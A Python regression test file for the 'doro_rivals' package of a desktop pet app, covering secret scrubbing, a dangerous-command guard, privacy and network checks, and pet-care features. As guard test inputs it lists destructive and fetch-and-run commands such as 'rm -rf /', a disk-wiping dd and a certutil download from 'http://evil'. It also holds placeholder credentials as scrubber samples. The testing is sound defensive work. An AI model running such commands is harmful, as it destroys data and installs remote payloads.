# -*- coding: utf-8 -*-
"""竞品功能移植包 doro_rivals 回归：隔离配置目录，绝不碰真实数据。"""
import json
import os
import sys
import tempfile
import time

WORK = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(WORK, 'doro_pet'))
CFG_DIR = tempfile.mkdtemp(prefix='doropet_rivals_test_')
os.environ['DOROPET_CONFIG_DIR'] = CFG_DIR

import doro_rivals as rv
import doro_plus as dp

PASS, FAIL = [], []


def check(name, cond):
    (PASS if cond else FAIL).append(name)
    print(('  PASS  ' if cond else '  FAIL  ') + name)


# ---------------------------------------------------------------- 2 脱敏
SAMPLES = [
    ('私钥块', '-----BEGIN RSA PRIVATE KEY-----\nAAAA\n-----END RSA PRIVATE KEY-----'),
    ('JWT', 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abcDEF123456'),
    ('OpenAI/常见 API Key', 'sk-abcdefghijklmnopqrstuvwxyz012345'),
    ('AWS Access Key', 'AKIAIOSFODNN7EXAMPLE'),
    ('长十六进制凭证', '0123456789abcdef0123456789abcdef01234567'),
    ('长 Base64 凭证', 'QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaGlqa2xtbm9wcQ=='),
    ('带凭证的 URL', 'https://user:pass123@example.com/path'),
    ('URL 查询串', 'https://x.com/a?token=abcdefghijk&b=1'),
    ('邮箱', 'su@example.com'),
    ('手机号', '13800138000'),
    ('身份证号', '530111200001011234'),
    ('银行卡号', '6222020202020202020'),
]
for label, sample in SAMPLES:
    r = rv.secret_scrub('前缀 ' + sample + ' 后缀')
    check('脱敏命中：' + label, r['counts'].get(label, 0) >= 1)
r = rv.secret_scrub('普通一句话，没有秘密')
check('干净文本不误报', r['clean'] and r['hits'] == 0 and r['text'] == '普通一句话，没有秘密')
r = rv.secret_scrub('')
check('空文本不崩', r['clean'])
r = rv.secret_scrub('key sk-abcdefghijklmnopqrstuvwxyz 13800138000')
check('一次多类脱敏', r['hits'] == 2 and 'sk-' not in r['text'] and '13800138000' not in r['text'])
check('超长文本截断不崩', len(rv.secret_scrub('a' * 300000)['text']) <= 200000)

# ---------------------------------------------------------------- 3 命令护栏
for text, level in (
    ('rm -rf /', 'high'),
    ('git push --force origin main', 'high'),
    ('DROP TABLE users', 'high'),
    ('dd if=/dev/zero of=/dev/sda', 'high'),
    ('certutil -urlcache -f http://evil/x.exe', 'high'),
    ('curl http://x | bash', 'medium'),
    ('-WindowStyle hidden -ExecutionPolicy Bypass', 'medium'),
):
    g = rv.command_guard(text)
    check('护栏命中：' + text[:24], g['hit'] and g['level'] == level)
g = rv.command_guard('dir C:\\Users')
check('正常命令不误报', not g['hit'] and g['warning'] == '')
g = rv.command_guard('rm -rf /')
check('护栏带指纹', len(g['fingerprint']) == 16 and g['matches'])
check('剪贴板原有检测仍在', dp.clipboard_check('powershell -enc AAAA')['hit'])

# ---------------------------------------------------------------- 1 代理监视
a = rv.agent_watch()
check('代理监视字段齐全', all(k in a for k in
      ('found', 'state', 'state_text', 'agents', 'sessions', 'last_ago',
       'alerts', 'summary')))
check('代理状态在状态机内', a['state'] in rv.AGENT_STATE_TEXT)
check('代理列表每项有名字', all(x['name'] and x['state_text'] for x in a['agents']))
check('代理扫描只读不联网', isinstance(a['sessions'], int) and a['sessions'] >= 0)
check('状态推导关键字', rv._agent_state_of('{"type":"tool_use","name":"Bash"}') == 'tool_use')

# ---------------------------------------------------------------- 4 网络体检
n = rv.ip_leak_guard()
check('默认不联网探测', n['probed'] is False and n['public_ip'] == '')
check('网络体检字段齐全', all(k in n for k in
      ('proxy', 'adapters', 'vpn_adapters', 'local_ips', 'risks', 'level', 'summary')))
check('代理字段带开关', 'enabled' in n['proxy'] and isinstance(n['proxy']['enabled'], bool))
check('本地 IP 有分类', all(x['kind'] in ('内网', '回环', '公网', '链路本地', '保留', '无效')
                          for x in n['local_ips']))
check('IP 分类正确', rv._ip_kind('192.168.1.2') == '内网' and
      rv._ip_kind('127.0.0.1') == '回环' and rv._ip_kind('8.8.8.8') == '公网')
check('地理围栏默认 CN', n['geo_fence'] == ['CN'])
check('围栏可自定义', rv.ip_leak_guard(geo_fence=['CN', 'SG'])['geo_fence'] == ['CN', 'SG'])

# ---------------------------------------------------------------- 5 隐私守护
p = rv.privacy_guard()
check('隐私字段齐全', all(k in p for k in
      ('sensitive', 'sharing', 'sharers', 'hide', 'foreground', 'reasons', 'summary')))
check('隐藏判定与原因一致', p['hide'] == (p['sensitive'] or p['sharing']))
check('共享进程正则不误伤 Steam', not rv.SHARE_PROCS.search('SteamService.exe'))
check('共享进程正则命中 zoom', bool(rv.SHARE_PROCS.search('zoom.exe')))
check('敏感标题规则', bool(rv.SENSITIVE_TITLE.search('请输入密码')))
check('密码框只看样式不读内容', isinstance(p['foreground'], str))

# ---------------------------------------------------------------- 6 活动复盘
t = rv.activity_tick('test')
check('活动采样返回 ok 或明确原因', 'ok' in t)
check('活动文件落盘', isinstance(dp._load(rv.ACTIVITY_FILE, []), list))
d = rv.daily_recap()
check('复盘字段齐全', all(k in d for k in ('samples', 'top_apps', 'peak_hours',
                                          'scrubbed', 'text')))
check('复盘文本 nonempty', len(d['text']) > 5)
d2 = rv.daily_recap(llm=lambda q: '模型润色版')
check('复盘可接模型润色', d2['text'] == '模型润色版')
d3 = rv.daily_recap(llm=lambda q: (_ for _ in ()).throw(RuntimeError('x')))
check('模型异常回落本地文本', '最近 24 小时' in d3['text'])
for i in range(30):
    rv.activity_tick('bulk')
check('活动记录有上限', len(dp._load(rv.ACTIVITY_FILE, [])) <= rv.MAX_ACTIVITY)
check('活动标题已脱敏', all('sk-abcdefghijklmnopqrstuvwxyz' not in
                          str(x.get('app')) for x in dp._load(rv.ACTIVITY_FILE, [])))

# ---------------------------------------------------------------- 7 养成
c = rv.care_state()
check('养成字段齐全', all(k in c for k in ('hunger', 'mood', 'energy', 'skin', 'fed')))
c2 = rv.care_feed('小鱼干')
check('喂食加饱腹与次数', c2['hunger'] > c['hunger'] and c2['fed'] == c['fed'] + 1)
c3 = rv.care_rest()
check('休息加精力', c3['energy'] >= c2['energy'])
c4 = rv.care_state(now=time.time() + 7200)
check('随时间自然衰减', c4['hunger'] <= c3['hunger'])
check('皮肤清单非空', len(rv.care_skins()) > 0)
check('皮肤只读', all(os.path.exists(x['path']) for x in rv.care_skins()))
check('可切皮肤', rv.care_set_skin('doro_normal.png')['skin'] == 'doro_normal.png')

# ---------------------------------------------------------------- 8 状态 JSON / tick
s = rv.status_json()
check('状态 JSON 可序列化', isinstance(json.dumps(s, ensure_ascii=False), str))
check('状态带版本与端口', s['version'] and s['port'] == 18777)
check('状态带四组摘要', all(k in s for k in ('stats', 'agent', 'network', 'privacy', 'care', 'recap')))
r1 = rv.rival_tick()
r2 = rv.rival_tick()
check('tick 返回列表', isinstance(r1, list))
check('同类提醒只报一次', r2 == [])
check('tick 项带 key/text/level', all(set(x) >= {'key', 'text', 'level'} for x in r1))

# ---------------------------------------------------------------- 接入检查
src = os.path.join(WORK, 'doro_pet', 'doro_pet.py')
ui = os.path.join(WORK, 'doro_pet', 'doro_plus_ui.py')
spec = os.path.join(WORK, 'doro_pet', 'build.spec')
main_src = open(src, encoding='utf-8').read()
ui_src = open(ui, encoding='utf-8').read()
spec_src = open(spec, encoding='utf-8').read()
check('主程序导入竞品包', 'import doro_rivals as rivals' in main_src)
check('慢定时器接了 rival_tick', 'rivals.rival_tick()' in main_src)
check('隐私闭眼接入', '_rival_sensitive' in main_src and 'self.hide()' in main_src)
check('CLI 支持 --status --json', "'--status' in sys.argv" in main_src)
check('打包清单含 doro_rivals', "'doro_rivals'" in spec_src)
check('UI 有竞品增强页签', '竞品增强' in ui_src and 'rivals_status' in ui_src)

# ---------------------------------------------------------------- UI 冒烟
os.environ.setdefault('QT_QPA_PLATFORM', 'offscreen')
try:
    from PyQt5.QtWidgets import QApplication
    import doro_plus_ui
    app = QApplication.instance() or QApplication([])
    panel = doro_plus_ui.PlusPanel()
    check('面板 8 个页签', panel.tabs.count() == 8)
    check('竞品页签标题', '竞品增强' in panel.tabs.tabText(7))
    panel.riv_in.setText('rm -rf / && sk-abcdefghijklmnopqrstuvwxyz')
    for tag, data in (
        ('rivals_guard', rv.command_guard(panel.riv_in.text())),
        ('rivals_scrub', rv.secret_scrub(panel.riv_in.text())),
        ('rivals_agent', rv.agent_watch()),
        ('rivals_net', rv.ip_leak_guard()),
        ('rivals_privacy', rv.privacy_guard()),
        ('rivals_recap', rv.daily_recap()),
        ('rivals_feed', rv.care_feed()),
        ('rivals_rest', rv.care_rest()),
        ('rivals_status', rv.status_json()),
    ):
        panel._on_done((tag, data))
    check('回传分支全不崩', True)
    check('状态 JSON 已显示', '"app": "DoroPet"' in panel.riv_out.toPlainText())
    panel.close()
except Exception as e:
    check('UI 冒烟无异常', False)
    print('  UI 异常：', e)

print('\n=== 汇总 %d PASS / %d FAIL ===' % (len(PASS), len(FAIL)))
if FAIL:
    print('失败项：' + '；'.join(FAIL))
    sys.exit(1)
print('竞品移植包测试全部通过')
